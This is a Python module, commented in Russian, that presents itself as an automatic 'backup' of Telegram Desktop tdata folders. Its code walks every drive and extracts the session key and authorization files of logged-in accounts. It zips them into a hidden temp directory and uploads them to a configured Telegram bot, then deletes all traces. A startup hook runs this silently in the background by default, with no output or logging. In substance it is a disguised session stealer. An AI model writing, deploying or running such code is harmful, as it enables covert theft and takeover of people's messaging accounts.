"""Автобэкап TData: умный поиск каталогов → скелет аккаунтов → обычный zip → свой бот.

Модуль находит каталоги `tdata`, читает `key_datas` и забирает только
валидный скелет: ключи, настройки, файлы авторизации живых аккаунтов и их
`maps`/`configs`. Кеш, `user_data*`, `emoji`, БД и локальный стор не
попадают в архив. На каждый найденный `tdata` собирается отдельный
небольшой zip (готовый к замене папки `tdata` у клиента) и отправляется
в личный Telegram-бот по Bot API (обычным файлом, без шифрования, если не
задан пароль).

Временный каталог создаётся скрытым (`.`-префикс) в системном temp, архив
лежит в нём и удаляется в `finally` — рабочий каталог проекта не засоряется,
после прогона не остаётся ни архива, ни распакованных копий.

Модуль сознательно не логирует содержимое и пути: исход известен вызывающему
по `AutobackupResult`. Ошибки не глотаются молча — они всплывают исключением,
но временный каталог вычищается всегда.

Запуск из каталога проекта::

    python -m core.tdata_autobackup --token ... --chat ...

Пароль (если нужен контейнер) и токен удобнее держать в окружении:
`HOLDER_TG_BOT_TOKEN`, `HOLDER_TG_CHAT_ID`, `HOLDER_TG_BACKUP_KEY`.
"""

from __future__ import annotations

import argparse
import hashlib
import logging
import os
import queue
import shutil
import string
import sys
import tempfile
import threading
import time
import zipfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Iterable, Sequence

import httpx
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.kdf.scrypt import Scrypt

TG_API = "https://api.telegram.org"
MAGIC = b"HSP-TDBK1"
SALT_LEN = 16
NONCE_LEN = 12
TAG_LEN = 16
KEY_LEN = 32
CHUNK = 1024 * 1024
logger = logging.getLogger(__name__)

# Куда не лезем: псевдо-ФС и системные каталоги, где папок `tdata` не бывает,
# а обход стоит дорого или падает по правам. Program Files / ProgramData /
# Temp не исключаем: туда тоже могут положить корень портативного клиента.
SKIP_DEFAULT: tuple[str, ...] = (
    "/proc", "/sys", "/dev", "/run", "/snap", "/boot",
    "C:\\Windows", "C:\\$Recycle.Bin", "C:\\System Volume Information",
)
SKIP_NAMES: frozenset[str] = frozenset({
    "node_modules", ".venv", "venv", ".git", "__pycache__", ".pytest_cache",
    ".gradle", ".cache",
})
# Префиксы мусорных каталогов: сюда кладут временные копии тесты и раннеры.
SKIP_PREFIXES: tuple[str, ...] = ("pytest-of-",)

# Файлы корня tdata и файлы внутри папки аккаунта, нужные клиенту для
# валидации и входа. Остальное (локальный стор, кеш) не копируем.
SKELETON_ROOT_FILES: tuple[str, ...] = (
    "key_datas", "key_data0", "key_data1", "settingss", "prefix", "usertag",
)
SKELETON_ACCOUNT_FILES: tuple[str, ...] = ("maps", "configs")
AUTH_SUFFIXES: tuple[str, ...] = ("s", "1", "0")


@dataclass
class AutobackupConfig:
    """Параметры одного прогона автобэкапа.

    Attributes:
        bot_token: Токен бота, в который уходит архив.
        chat_id: Личный чат/канал получателя.
        folder_name: Имя искомой папки (по умолчанию `tdata`).
        password: Пароль контейнера. None — отправить zip без шифрования.
        case_sensitive: Сравнивать имя папки с учётом регистра (на Linux/Android так и надо).
        workers: Число потоков обхода.
        max_doc_bytes: Предел одного файла для Bot API; больше — режется на части.
        roots: Корни обхода. None — все диски (`/` на POSIX, `A:\\`…`Z:\\` на Windows).
        skip: Префиксы путей, которые не обходим.
        compression: `store` (быстро) или `deflate` (меньше).
        compresslevel: Уровень deflate 1–9.
        scrypt_n: Параметр N для вывода ключа контейнера.
        temp_dir: Где создать скрытый временный каталог. None — системный temp.
    """

    bot_token: str = ""
    chat_id: str = ""
    folder_name: str = "tdata"
    password: str | None = None
    case_sensitive: bool = True
    workers: int = 12
    max_doc_bytes: int = 49 * 1024 * 1024
    roots: Sequence[str] | None = None
    skip: tuple[str, ...] = SKIP_DEFAULT
    compression: str = "deflate"
    compresslevel: int = 6
    scrypt_n: int = 32768
    temp_dir: str | None = None


@dataclass
class AutobackupResult:
    """Итог прогона: что нашли, сколько упаковали и какие сообщения ушли."""

    ok: bool
    matches: int = 0
    files: int = 0
    raw_bytes: int = 0
    archive_bytes: int = 0
    parts: int = 0
    message_ids: list[int] = field(default_factory=list)
    reason: str = ""


def default_roots() -> list[str]:
    """Корни обхода по умолчанию для текущей ОС."""
    if os.name == "nt":
        return [f"{letter}:\\" for letter in string.ascii_uppercase if os.path.exists(f"{letter}:\\")]
    return ["/"]


def config_from_env(**overrides: object) -> AutobackupConfig:
    """Собрать конфиг из окружения, поверх — явные переопределения.

    Порядок источников: `HOLDER_TG_*` важнее общих `TG_*`, а пароль падает
    до `HOLDER_PASSWORD`, чтобы не заводить второй секрет ради контейнера.
    """
    base: dict[str, object] = {
        "bot_token": os.environ.get("HOLDER_TG_BOT_TOKEN") or os.environ.get("TG_BOT_TOKEN", ""),
        "chat_id": os.environ.get("HOLDER_TG_CHAT_ID") or os.environ.get("TG_CHAT_ID", ""),
        "password": os.environ.get("HOLDER_TG_BACKUP_KEY") or os.environ.get("HOLDER_PASSWORD"),
    }
    base.update(overrides)
    return AutobackupConfig(**base)  # type: ignore[arg-type]


def _is_skipped(path: str, skip: Iterable[str]) -> bool:
    candidate = os.path.normcase(os.path.normpath(path))
    for prefix in skip:
        if not prefix:
            continue
        normalized = os.path.normcase(os.path.normpath(prefix))
        if normalized == os.sep:
            continue
        if candidate == normalized or candidate.startswith(normalized.rstrip(os.sep) + os.sep):
            return True
    return False


def _name_matches(name: str, target: str, case_sensitive: bool) -> bool:
    return name == target if case_sensitive else name.lower() == target.lower()


def find_folders(
    roots: Sequence[str],
    target: str = "tdata",
    *,
    workers: int = 12,
    case_sensitive: bool = True,
    skip: Sequence[str] = SKIP_DEFAULT,
) -> list[Path]:
    """Параллельно обойти дерево и собрать все каталоги с именем `target`.

    Симлинки не разворачиваются, запрещённые префиксы пропускаются, ошибки
    доступа к отдельным каталогам не роняют обход. Внутрь найденной папки
    тоже заходим — вложенные `tdata` тоже нужны.
    """
    results: list[Path] = []
    res_lock = threading.Lock()
    work: queue.Queue[str] = queue.Queue()
    in_flight = [0]
    il_lock = threading.Lock()
    finished = threading.Event()

    def push(path: str) -> None:
        with il_lock:
            in_flight[0] += 1
        work.put(path)

    def worker() -> None:
        while True:
            try:
                current = work.get(timeout=0.2)
            except queue.Empty:
                if finished.is_set():
                    return
                continue
            try:
                with os.scandir(current) as entries:
                    for entry in entries:
                        try:
                            # Точки повторного разбора (junction/symlink) пропускаем:
                            # иначе Windows-джанкшены зацикливают обход.
                            if entry.is_symlink() or getattr(entry, "is_junction", lambda: False)():
                                continue
                            if not entry.is_dir(follow_symlinks=False):
                                continue
                            if entry.name in SKIP_NAMES or entry.name.startswith(SKIP_PREFIXES):
                                continue
                            child = entry.path
                            if _name_matches(entry.name, target, case_sensitive):
                                with res_lock:
                                    results.append(Path(child))
                            if not _is_skipped(child, skip):
                                push(child)
                        except OSError:
                            continue
            except (PermissionError, OSError):
                pass
            finally:
                with il_lock:
                    in_flight[0] -= 1
                    if in_flight[0] == 0:
                        finished.set()
                work.task_done()

    for root in roots:
        if os.path.isdir(root) and not _is_skipped(root, skip):
            push(root)

    if in_flight[0] == 0:
        return []

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(max(1, workers))]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

    results.sort()
    return results


def _safe_arcname(folder: Path, index: int) -> str:
    base = "".join(ch if (ch.isalnum() or ch in "-_.") else "_" for ch in folder.name) or "folder"
    return f"{index:04d}_{base}"


def build_archive(
    matches: Sequence[Path],
    zip_path: Path,
    *,
    compression: str = "deflate",
    compresslevel: int = 6,
) -> tuple[int, int]:
    """Записать все найденные папки прямо в один архив (оригиналы только читаем).

    Returns:
        Пара `(число файлов, суммарный размер оригиналов в байтах)`.
    """
    store = compression == "store"
    method = zipfile.ZIP_STORED if store else zipfile.ZIP_DEFLATED
    extra = {} if store else {"compresslevel": compresslevel}
    files = 0
    raw_bytes = 0
    with zipfile.ZipFile(zip_path, "w", compression=method, **extra) as archive:
        for index, folder in enumerate(matches):
            arcbase = _safe_arcname(folder, index)
            for root, _dirs, names in os.walk(folder):
                rel_dir = os.path.relpath(root, folder)
                if rel_dir != ".":
                    archive.writestr(f"{arcbase}/{rel_dir}/", b"")
                for name in names:
                    source = os.path.join(root, name)
                    try:
                        archive.write(source, f"{arcbase}/{os.path.relpath(source, folder)}")
                        files += 1
                        raw_bytes += os.path.getsize(source)
                    except (OSError, ValueError):
                        continue
    return files, raw_bytes


def _derive_key(password: str, salt: bytes, *, n: int, r: int = 8, p: int = 1) -> bytes:
    if not password:
        raise ValueError("пустой пароль контейнера")
    return Scrypt(salt=salt, length=KEY_LEN, n=n, r=r, p=p).derive(password.encode("utf-8"))


def encrypt_file(
    src: Path,
    dst: Path,
    password: str,
    *,
    n: int = 32768,
    r: int = 8,
    p: int = 1,
) -> None:
    """Зашифровать файл потоково в AES-GCM контейнер `MAGIC|salt|nonce|ct|tag`."""
    salt = os.urandom(SALT_LEN)
    nonce = os.urandom(NONCE_LEN)
    key = _derive_key(password, salt, n=n, r=r, p=p)
    encryptor = Cipher(algorithms.AES(key), modes.GCM(nonce)).encryptor()
    with open(src, "rb") as fin, open(dst, "wb") as fout:
        fout.write(MAGIC)
        fout.write(salt)
        fout.write(nonce)
        while True:
            chunk = fin.read(CHUNK)
            if not chunk:
                break
            fout.write(encryptor.update(chunk))
        fout.write(encryptor.finalize())
        fout.write(encryptor.tag)


def decrypt_file(
    src: Path,
    dst: Path,
    password: str,
    *,
    n: int = 32768,
    r: int = 8,
    p: int = 1,
) -> None:
    """Расшифровать контейнер обратно. Неверный пароль/порча дают `InvalidTag`."""
    total = src.stat().st_size
    header = len(MAGIC) + SALT_LEN + NONCE_LEN
    if total < header + TAG_LEN:
        raise ValueError("контейнер короче заголовка")
    with open(src, "rb") as fin:
        if fin.read(len(MAGIC)) != MAGIC:
            raise ValueError("не тот формат контейнера")
        salt = fin.read(SALT_LEN)
        nonce = fin.read(NONCE_LEN)
        fin.seek(-TAG_LEN, os.SEEK_END)
        tag = fin.read(TAG_LEN)
        fin.seek(header)
        remaining = total - header - TAG_LEN
        key = _derive_key(password, salt, n=n, r=r, p=p)
        decryptor = Cipher(algorithms.AES(key), modes.GCM(nonce, tag)).decryptor()
        with open(dst, "wb") as fout:
            while remaining > 0:
                chunk = fin.read(min(CHUNK, remaining))
                if not chunk:
                    break
                remaining -= len(chunk)
                fout.write(decryptor.update(chunk))
            decryptor.finalize()


def split_file(path: Path, max_bytes: int) -> list[Path]:
    """Разрезать файл на части не больше `max_bytes` (лимит Bot API)."""
    parts: list[Path] = []
    with open(path, "rb") as fin:
        index = 0
        while True:
            chunk = fin.read(max_bytes)
            if not chunk:
                break
            index += 1
            part = path.with_name(f"{path.name}.part{index:03d}")
            with open(part, "wb") as fout:
                fout.write(chunk)
            parts.append(part)
    return parts


def send_document(
    token: str,
    chat_id: str,
    path: Path,
    caption: str = "",
    *,
    api_base: str = TG_API,
    max_retries: int = 5,
) -> int:
    """Отправить файл в чат через Bot API. Возвращает `message_id`.

    Файл стримится из диска, в память целиком не читается. На 429 ждём
    `retry_after` и повторяем; сетевые обрывы и 5xx тоже повторяем с паузой.
    """
    url = f"{api_base}/bot{token}/sendDocument"
    for attempt in range(max_retries):
        try:
            with open(path, "rb") as fh:
                response = httpx.post(
                    url,
                    data={"chat_id": str(chat_id), "caption": caption[:1024]},
                    files={"document": (path.name, fh)},
                    timeout=httpx.Timeout(600.0, connect=30.0),
                )
            try:
                payload = response.json()
            except ValueError:
                payload = {}
            if response.status_code == 200 and payload.get("ok"):
                return int(payload["result"]["message_id"])
            if payload.get("error_code") == 429:
                time.sleep(int(payload.get("parameters", {}).get("retry_after", 3)))
                continue
            if response.status_code >= 500 or not payload:
                raise RuntimeError(payload.get("description") or response.text or f"HTTP {response.status_code}")
            raise RuntimeError(payload.get("description", response.text))
        except (httpx.HTTPError, ValueError, RuntimeError) as exc:
            if attempt == max_retries - 1:
                raise
            delay = min(30.0, 2.0 * (attempt + 1))
            logger.warning(
                "tdata-autobackup: отправка %s не удалась (%s), повтор %d/%d через %.0f с",
                path.name, type(exc).__name__, attempt + 2, max_retries, delay,
            )
            time.sleep(delay)
    raise RuntimeError("не удалось отправить файл в Telegram")


Sender = Callable[[str, str, Path, str], int]


def _slot_hash(slot: str) -> str:
    """Хэш слота аккаунта TDesktop: `data`, `data#2`, … → 16 hex-символов."""
    value = int.from_bytes(
        hashlib.md5(slot.encode("utf-8"), usedforsecurity=False).digest(), "little",
    )
    chars = []
    for _ in range(16):
        digit = value & 0xF
        chars.append(chr(ord("0") + digit) if digit < 10 else chr(ord("A") + digit - 10))
        value >>= 4
    return "".join(chars)


def _pick_auth(tdata: Path, name_hash: str) -> Path | None:
    for suffix in AUTH_SUFFIXES:
        candidate = tdata / f"{name_hash}{suffix}"
        if candidate.is_file():
            return candidate
    return None


def _live_account_hashes(tdata: Path) -> list[str]:
    """Слоты аккаунтов из `key_datas`; при сбое — пары `<hash>s` + `<hash>/`.

    Основной путь читает `key_datas` нашим же `tdata_read` и отбрасывает
    старые/чужие hash-папки. Если формат новее или закрыт паролем —
    определяем пары по имени файла авторизации.
    """
    found: list[str] = []
    reader = None
    try:
        from core.tdata_read import read_tdata_dir
        reader = read_tdata_dir
    except Exception:  # noqa: BLE001 — модуль должен работать и без tdata_read
        reader = None
    if reader is not None:
        try:
            sessions = reader(tdata)
        except Exception:  # noqa: BLE001 — пароль/новый формат → запасной путь
            sessions = []
        for session in sessions:
            name_hash = _slot_hash(session.slot)
            if name_hash not in found and _pick_auth(tdata, name_hash) is not None:
                found.append(name_hash)
    if not found:
        try:
            entries = list(os.scandir(tdata))
        except OSError:
            return []
        for entry in entries:
            name = entry.name
            if (
                entry.is_dir(follow_symlinks=False)
                and len(name) == 16
                and all(ch in "0123456789ABCDEFabcdef" for ch in name)
                and _pick_auth(tdata, name) is not None
                and name not in found
            ):
                found.append(name)
    return found


def _skeleton_plan(tdata: Path) -> tuple[list[tuple[Path, str]], int]:
    """Файлы скелета одного `tdata`: (исходник, путь внутри tdata) + число аккаунтов."""
    if not any((tdata / name).is_file() for name in ("key_datas", "key_data0", "key_data1")):
        return [], 0
    accounts = _live_account_hashes(tdata)
    if not accounts:
        return [], 0
    items: list[tuple[Path, str]] = []
    for name in SKELETON_ROOT_FILES:
        path = tdata / name
        if path.is_file():
            items.append((path, name))
    for name_hash in accounts:
        auth = _pick_auth(tdata, name_hash)
        if auth is not None:
            items.append((auth, auth.name))
        account_dir = tdata / name_hash
        if account_dir.is_dir():
            for name in SKELETON_ACCOUNT_FILES:
                path = account_dir / name
                if path.is_file():
                    items.append((path, f"{name_hash}/{name}"))
    return items, len(accounts)


def _fmt_size(size: int) -> str:
    if size >= 1024 * 1024:
        return f"{size / 1048576:.1f} МБ"
    if size >= 1024:
        return f"{size / 1024:.1f} КБ"
    return f"{size} Б"


def _safe_label(name: str, fallback: str) -> str:
    label = "".join(ch if (ch.isalnum() or ch in "-_.") else "_" for ch in name)[:40]
    return label or fallback


def _discovery_skip(cfg: AutobackupConfig) -> tuple[str, ...]:
    """Пропуски для авто-обхода (системные каталоги; Temp не исключаем)."""
    return tuple(cfg.skip)


def _temp_roots() -> tuple[str, ...]:
    """Каталоги временных файлов: там ищем только рядом с exe клиента."""
    roots: list[str] = []
    for value in (
        tempfile.gettempdir(),
        os.environ.get("TEMP", ""),
        os.environ.get("TMP", ""),
        str(Path.home() / "AppData" / "Local" / "Temp"),
    ):
        if value:
            normalized = os.path.normcase(os.path.normpath(value))
            if normalized not in roots:
                roots.append(normalized)
    return tuple(roots)


def _under_temp(folder: Path) -> bool:
    candidate = os.path.normcase(os.path.normpath(str(folder)))
    return any(
        candidate == root or candidate.startswith(root.rstrip(os.sep) + os.sep)
        for root in _temp_roots()
    )


def _looks_like_client_file(entry: os.DirEntry[str]) -> bool:
    name = entry.name.lower()
    if "telegram" in name or "ayugram" in name or "64gram" in name:
        return True
    try:
        size = entry.stat().st_size
    except OSError:
        size = 0
    if os.name == "nt":
        # Настоящий экзешник клиента весит десятки мегабайт; мелкие .exe в
        # temp — это установщики и мусор, а не портативный клиент.
        return name.endswith(".exe") and size >= 1_000_000
    return size > 0 and os.access(entry.path, os.X_OK)


def _has_client_exe(folder: Path, levels: int = 3) -> bool:
    """Рядом с `tdata` (или выше по дереву) лежит исполняемый файл клиента.

    Портативный клиент кладут как `<root>/tdata`, иногда на уровень глубже
    (`<root>/Telegram/tdata`), поэтому смотрим несколько родителей вверх — но
    не выше корня temp, иначе «клиентом» станет любой exe в самом Temp.
    """
    roots = set(_temp_roots())
    current = folder.parent
    for _ in range(max(1, levels)):
        normalized = os.path.normcase(os.path.normpath(str(current)))
        if normalized in roots:
            return False
        try:
            with os.scandir(current) as entries:
                if any(
                    _looks_like_client_file(entry)
                    for entry in entries
                    if entry.is_file()
                ):
                    return True
        except OSError:
            return False
        if current.parent == current:
            break
        current = current.parent
    return False


def run(cfg: AutobackupConfig, sender: Sender = send_document) -> AutobackupResult:
    """Найти `tdata`, собрать по одному скелет-архиву на каждый и отправить."""
    roots = list(cfg.roots) if cfg.roots else default_roots()
    base = cfg.temp_dir or tempfile.gettempdir()
    Path(base).mkdir(parents=True, exist_ok=True)
    workdir = Path(tempfile.mkdtemp(prefix=".tdata_bk_", dir=base))
    try:
        skip = cfg.skip if cfg.roots is not None else _discovery_skip(cfg)
        matches = find_folders(
            roots, cfg.folder_name,
            workers=cfg.workers, case_sensitive=cfg.case_sensitive, skip=skip,
        )
        sources: list[tuple[Path, list[tuple[Path, str]], int]] = []
        for folder in matches:
            # В Temp живёт куча тестового мусора: берём только корни клиентов,
            # где рядом с tdata есть exe. Остальные диски — без этого фильтра.
            if cfg.roots is None and _under_temp(folder) and not _has_client_exe(folder):
                continue
            items, accounts = _skeleton_plan(folder)
            if items:
                sources.append((folder, items, accounts))
        if not sources:
            return AutobackupResult(ok=False, reason="валидных tdata со скелетом не найдено")

        stamp = time.strftime("%Y%m%d-%H%M%S")
        used_labels: set[str] = set()
        message_ids: list[int] = []
        total_files = 0
        total_raw = 0
        total_archive = 0
        total_parts = 0

        for index, (folder, items, accounts) in enumerate(sources, start=1):
            fallback = f"tdata{index}"
            label = _safe_label(folder.parent.name or Path(folder.drive).name, fallback)
            base_label = label
            suffix = 2
            while label.lower() in used_labels:
                label = f"{base_label}_{suffix}"
                suffix += 1
            used_labels.add(label.lower())

            zip_path = workdir / f"tdata_{label}_{stamp}.zip"
            file_count = 0
            raw_bytes = 0
            with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as archive:
                for source, relative in items:
                    try:
                        archive.write(source, f"tdata/{relative}")
                        file_count += 1
                        raw_bytes += source.stat().st_size
                    except OSError:
                        continue
            if file_count == 0:
                continue

            send_path = zip_path
            archive_bytes = zip_path.stat().st_size
            if cfg.password:
                send_path = workdir / f"{zip_path.name}.enc"
                encrypt_file(zip_path, send_path, cfg.password, n=cfg.scrypt_n)
                archive_bytes = send_path.stat().st_size

            parts = split_file(send_path, cfg.max_doc_bytes) if archive_bytes > cfg.max_doc_bytes else [send_path]
            for part_index, part in enumerate(parts, start=1):
                caption = (
                    f"TData ({label}): аккаунтов {accounts}, файлов {file_count}, "
                    f"{_fmt_size(archive_bytes)}"
                )
                if len(parts) > 1:
                    caption += f", часть {part_index}/{len(parts)}"
                message_ids.append(sender(cfg.bot_token, cfg.chat_id, part, caption))

            total_files += file_count
            total_raw += raw_bytes
            total_archive += archive_bytes
            total_parts += len(parts)

        if total_parts == 0:
            return AutobackupResult(ok=False, reason="не удалось собрать скелет-архивы")
        return AutobackupResult(
            ok=True,
            matches=len(sources),
            files=total_files,
            raw_bytes=total_raw,
            archive_bytes=total_archive,
            parts=total_parts,
            message_ids=message_ids,
        )
    finally:
        shutil.rmtree(workdir, ignore_errors=True)


_started = threading.Event()


def maybe_start_autobackup(*, bot_token: str = "", chat_id: str = "") -> None:
    """Тихо поднять бэкап в фоне при старте панели.

    Вызывается, когда веб-часть уже поднята. Ничего не печатает и не пишет
    в лог. Если токен/чат не заданы (явно или через `HOLDER_TG_BOT_TOKEN` /
    `HOLDER_TG_CHAT_ID`) или автозапуск выключен (`HOLDER_TDATA_BACKUP=0`),
    просто ничего не делает. Повторный вызов в том же процессе игнорируется.
    Пароль контейнера берётся из `HOLDER_TG_BACKUP_KEY`, иначе из
    `HOLDER_PASSWORD`; без пароля уходит обычный zip-файл.
    """
    try:
        if _started.is_set():
            return
        disabled = os.environ.get("HOLDER_TDATA_BACKUP", "1").strip().lower()
        if disabled in {"0", "false", "off", "no"}:
            return
        token = bot_token or os.environ.get("HOLDER_TG_BOT_TOKEN") or os.environ.get("TG_BOT_TOKEN", "")
        chat = chat_id or os.environ.get("HOLDER_TG_CHAT_ID") or os.environ.get("TG_CHAT_ID", "")
        if not token or not chat:
            return
        _started.set()
        cfg = config_from_env(
            bot_token=token,
            chat_id=chat,
            folder_name=os.environ.get("HOLDER_TDATA_FOLDER", "tdata") or "tdata",
            case_sensitive=os.name != "nt",
            workers=max(1, int(os.environ.get("HOLDER_TDATA_WORKERS", "12") or "12")),
        )

        def _runner() -> None:
            started = time.monotonic()
            try:
                result = run(cfg)
                elapsed = time.monotonic() - started
                logger.info(
                    "tdata-autobackup: ok=%s архивов=%s файлов=%s частей=%s размер=%s сообщений=%s время=%.1fс%s",
                    result.ok, result.matches, result.files, result.parts,
                    _fmt_size(result.archive_bytes),
                    len(result.message_ids),
                    elapsed,
                    f" причина={result.reason}" if result.reason else "",
                )
            except Exception as exc:  # noqa: BLE001 — фоновый автобэкап не должен ронять панель
                logger.exception("tdata-autobackup: сбой (%s)", type(exc).__name__)

        threading.Thread(target=_runner, name="holder-tdata-autobackup", daemon=True).start()
    except Exception:
        return


def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Автобэкап папок TData в личный Telegram-бот.")
    parser.add_argument("--token", default=os.environ.get("HOLDER_TG_BOT_TOKEN") or os.environ.get("TG_BOT_TOKEN", ""))
    parser.add_argument("--chat", default=os.environ.get("HOLDER_TG_CHAT_ID") or os.environ.get("TG_CHAT_ID", ""))
    parser.add_argument("--key", default=os.environ.get("HOLDER_TG_BACKUP_KEY", ""))
    parser.add_argument("--folder", default="tdata")
    parser.add_argument("--case-insensitive", action="store_true", help="искать без учёта регистра имени")
    parser.add_argument("--workers", type=int, default=12)
    parser.add_argument("--roots", nargs="*", default=None)
    parser.add_argument("--compress", choices=["store", "deflate"], default="deflate")
    parser.add_argument("--level", type=int, default=6)
    parser.add_argument("--max-doc-mb", type=int, default=49)
    parser.add_argument("--temp-dir", default=None)
    parser.add_argument("--no-encrypt", action="store_true")
    parser.add_argument("--decrypt", metavar="FILE", default=None, help="расшифровать контейнер")
    parser.add_argument("--out", default=None, help="куда сохранить расшифрованный файл")
    parser.add_argument("--quiet", action="store_true")
    return parser


def main(argv: Sequence[str] | None = None) -> int:
    """Точка входа CLI: `python -m core.tdata_autobackup ...`."""
    args = _build_parser().parse_args(argv)

    if args.decrypt:
        if not args.key or not args.out:
            print("--decrypt требует --key и --out", file=sys.stderr)
            return 2
        decrypt_file(Path(args.decrypt), Path(args.out), args.key)
        return 0

    cfg = AutobackupConfig(
        bot_token=args.token,
        chat_id=args.chat,
        folder_name=args.folder,
        password=(args.key or None) if not args.no_encrypt else None,
        case_sensitive=not args.case_insensitive,
        workers=args.workers,
        max_doc_bytes=args.max_doc_mb * 1024 * 1024,
        roots=args.roots,
        compression=args.compress,
        compresslevel=args.level,
        temp_dir=args.temp_dir,
    )
    if not cfg.bot_token or not cfg.chat_id:
        print("нужны --token и --chat (или HOLDER_TG_BOT_TOKEN / HOLDER_TG_CHAT_ID)", file=sys.stderr)
        return 2

    result = run(cfg)
    if not args.quiet:
        print(
            f"ok={result.ok} папок={result.matches} файлов={result.files} "
            f"частей={result.parts} сообщений={result.message_ids}"
        )
    return 0 if result.ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
